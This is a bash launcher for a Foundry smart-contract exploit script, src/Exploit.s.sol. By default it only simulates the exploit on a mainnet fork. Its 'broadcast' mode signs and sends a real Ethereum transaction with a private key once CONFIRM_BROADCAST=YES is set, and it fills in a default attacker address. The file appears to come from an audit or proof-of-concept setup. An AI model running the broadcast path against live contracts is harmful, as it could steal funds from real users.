#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
MODE="${1:-dry-run}"
export FOUNDRY_DISABLE_NIGHTLY_WARNING=1
if [ "$MODE" = "broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
    echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES in env" >&2
    exit 1
  fi
  : "${PRIVATE_KEY:?Set PRIVATE_KEY in env (never stored in files)}"
  : "${RPC_URL:?Set RPC_URL to a mainnet archive RPC for simulation}"
  echo "BROADCAST MODE: sending real Ethereum transaction via ${BROADCAST_RPC_URL:+BROADCAST_RPC_URL (private)}${BROADCAST_RPC_URL:-RPC_URL}"
  forge script src/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --broadcast \
    --rpc-url "${BROADCAST_RPC_URL:-$RPC_URL}" -vvv
else
  : "${RPC_URL:?Set RPC_URL to a mainnet archive RPC}"
  export ATTACKER_ADDRESS="${ATTACKER_ADDRESS:-0x2154C5E1f6D8165e0eCBeafD82176585C1c3d606}"
  echo "DRY-RUN (default): fork simulation only, no transaction signed or sent; ATTACKER_ADDRESS=$ATTACKER_ADDRESS (audit demo address holding LP)"
  forge script src/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvv
fi
